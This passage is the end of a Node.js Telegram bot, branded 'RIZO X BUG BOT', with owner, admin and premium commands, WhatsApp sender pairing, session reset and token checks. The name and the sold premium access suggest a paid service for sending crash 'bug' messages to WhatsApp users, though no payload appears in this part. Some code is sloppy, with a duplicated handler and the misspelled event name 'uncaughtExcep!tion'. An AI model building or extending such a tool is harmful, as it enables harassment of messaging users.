`, { parse_mode: "HTML" }).catch(() => {});
    }
});

// ====================== ADMIN/PREMIUM CMD ======================
bot.command("addadmin", checkOwner, (ctx) => {
  const args = ctx.message.text.split(" ");
  if (args.length < 2) return ctx.reply("❌ Wrong Format!. Example: /addadmin 12345678");
  const userId = args[1];
  if (adminUsers.includes(userId)) return ctx.reply(`✅ User ${userId} is already admin.`);
  adminUsers.push(userId);
  saveJSON(adminFile, adminUsers);
  return ctx.reply(`✅ User ${userId} is now admin!`);
});

bot.command("deladmin", checkOwner, (ctx) => {
  const args = ctx.message.text.split(" ");
  if (args.length < 2) return ctx.reply("❌ Wrong Format!. Example : /deladmin 12345678");
  const userId = args[1];
  if (!adminUsers.includes(userId)) return ctx.reply(`❌ User ${userId} is not in Admin list.`);
  adminUsers = adminUsers.filter((id) => id !== userId);
  saveJSON(adminFile, adminUsers);
  return ctx.reply(`🚫 User ${userId} has been removed from Admin.`);
});

bot.command("cekprem", (ctx) => {
  const userId = ctx.from.id.toString();
  const chatId = ctx.chat.id.toString();
  
  if (isPremiumUser(userId, chatId)) {
    const premiumUsers = loadPremiumUsers();
    const expiry = premiumUsers[userId] || premiumUsers[chatId];
    return ctx.reply(`✅ Status: Premium Active.\n📅 Expires on: ${expiry}`);
  } else {
    return ctx.reply(`❌ You do not have premium status.`);
  }
});

bot.command("listadmin", checkOwner, (ctx) => {
  if (!adminUsers.length) return ctx.reply("📋 No admins yet.");
  ctx.reply(`📋 LIST ADMIN:\n\n${adminUsers.map((u, i) => `${i + 1}. ${u}`).join("\n")}`);
});

bot.command("listprem", checkOwner, (ctx) => {
  const premiumUsers = loadPremiumUsers();
  const entries = Object.entries(premiumUsers);

  if (entries.length === 0) {
    return ctx.reply("📋 No premium users yet.");
  }

  let listText = "📋 <b>PREMIUM USER LIST:</b>\n\n";
  entries.forEach(([userId, expiryDate], index) => {
    listText += `${index + 1}. ID: <code>${userId}</code>\n    └ Expired: <b>${expiryDate}</b>\n\n`;
  });

  ctx.reply(listText, { parse_mode: "HTML" });
});

// ====================== PAIRING ======================
bot.command("addsender", checkOwner, async (ctx) => {
   if (ctx.from.id != OWNER_IDS) {
        return ctx.reply("❌ ☇ Access for owner only");
    }
    
  const args = ctx.message.text.split(" ")[1];
  if (!args) return ctx.reply("🪧 ☇ Format: /addsender 62×××");

  const phoneNumber = args.replace(/[^0-9]/g, "");
  if (!phoneNumber) return ctx.reply("❌ ☇ Invalid number");

  try {
    if (!sock) return ctx.reply("❌ ☇ Socket not ready, try again later");
    if (sock.authState.creds.registered) {
      return ctx.reply(`✅ ☇ WhatsApp already connected with number: ${phoneNumber}`);
    }

    const code = await sock.requestPairingCode(phoneNumber, "YUNSZANS");  
    const formattedCode = code?.match(/.{1,4}/g)?.join("-") || code;  

    const pairingMenu = `
<blockquote><pre>⬡═―—⊱ ⎧ RIZO X BUG BOT ⎭ ⊰―—═⬡</pre></blockquote>
⬡ Number: ${phoneNumber}
⬡ Pairing Code: ${formattedCode}
⬡ Status: Not Connected`;

    const sentMsg = await ctx.telegram.sendVideo(ctx.chat.id, getRandomImage(), {
      caption: pairingMenu,  
      parse_mode: "HTML"  
    });  

    lastPairingMessage = {  
      chatId: ctx.chat.id,  
      messageId: sentMsg.message_id,  
      phoneNumber,  
      pairingCode: formattedCode
    };

  } catch (err) {
    console.error(err);
  }
});

if (sock) {
  sock.ev.on("connection.update", async (update) => {
    if (update.connection === "open" && lastPairingMessage) {
      const updateConnectionMenu = `
<blockquote><pre>⬡═―—⊱ ⎧ RIZO X BUG BOT ⎭ ⊰―—═⬡</pre></blockquote>
⬡ Number: ${lastPairingMessage.phoneNumber}
⬡ Pairing Code: ${lastPairingMessage.pairingCode}
⬡ Status: Connected`;

      try {  
        await bot.telegram.editMessageCaption(  
          lastPairingMessage.chatId,  
          lastPairingMessage.messageId,  
          undefined,  
          updateConnectionMenu,  
          { parse_mode: "HTML" }  
        );  
      } catch (e) {  
      }  
    }
  });
}

if (sock) {
  sock.ev.on("connection.update", async (update) => {
    if (update.connection === "open" && lastPairingMessage) {
      const updateConnectionMenu = `
<blockquote><pre>⬡═―—⊱ ⎧ RIZO X BUG BOT ⎭ ⊰―—═⬡</pre></blockquote>
⌑ Number: ${lastPairingMessage.phoneNumber}
⌑ Pairing Code: ${lastPairingMessage.pairingCode}
⌑ Status: Connected`;

      try {  
        await bot.telegram.editMessageCaption(  
          lastPairingMessage.chatId,  
          lastPairingMessage.messageId,  
          undefined,  
          updateConnectionMenu,  
          { parse_mode: "HTML" }  
        );  
      } catch (e) {  
      }  
    }
  });
}

startSesi();

bot.command("resetsession", checkOwner, async (ctx) => {
  if (ctx.from.id != OWNER_IDS) {
    return ctx.reply("❌ ☇ Access for owner only");
  }

  try {
    const sessionDirs = ["./session", "./sessions"];
    let deleted = false;

    for (const dir of sessionDirs) {
      if (fs.existsSync(dir)) {
        fs.rmSync(dir, { recursive: true, force: true });
        deleted = true;
      }
    }

    if (deleted) {
      await ctx.reply("✅ ☇ Session successfully deleted, panel will restart");
      setTimeout(() => {
        process.exit(1);
      }, 2000);
    } else {
      ctx.reply("🪧 ☇ No session folder found");
    }
  } catch (err) {
    console.error(err);
    ctx.reply("❌ ☇ Failed to delete session");
  }
});

// ====================== STATUS ======================
bot.command("status", checkOwner, checkAdmin, async (ctx) => {
  try {
    const waStatus = sock && sock.user ? "✅ Connected" : "❌ Not Connected";
    const message = `
<blockquote>
┏━━━━━━━━━━━━━━━━━━━━
┃ WHATSAPP STATUS
┣━━━━━━━━━━━━━━━━━━━━
┃ ⌬ STATUS : ${waStatus}
┗━━━━━━━━━━━━━━━━━━━━
</blockquote>
`;
    await ctx.reply(message, { parse_mode: "HTML" });
  } catch (error) {
    ctx.reply("❌ Failed to display bot status.");
  }
});

// ====================== ERROR HANDLER ======================
bot.catch((err, ctx) => {
  console.log(chalk.red(`[Bot Error] ${ctx.updateType}:`), err.message);
});
process.on("unhandledRejection", (reason) => {
});
process.on("uncaughtExcep!tion", (err) => {
  console.log(chalk.red("[Uncaught Exception]"), err.message);
});

// ==========================================
// RUN TOKEN VALIDATION & START BOT
// ==========================================
(async () => {
  try {
    console.log(chalk.bold.blue('Validating bot token...'));
    await validateBotToken();
    
    bot.launch();
    console.log(chalk.green('[SUCCESS] Bot started successfully, token valid!'));

    keepTokenValidationAlive();
  } catch (err) {
    // Error already handled by fatalTokenValidation
  }
})();

// ==========================================
// PUT GLOBAL ERROR HANDLER HERE (AT THE VERY BOTTOM)
// ==========================================
bot.catch((err, ctx) => {
  console.error(`An error occurred on update ${ctx.updateType}:`, err);
  // Ignore 403 (Forbidden) and 429 (Too Many Requests) errors so bot doesn't die
  if (err.response && (err.response.error_code === 403 || err.response.error_code === 429)) {
    return;
  }
});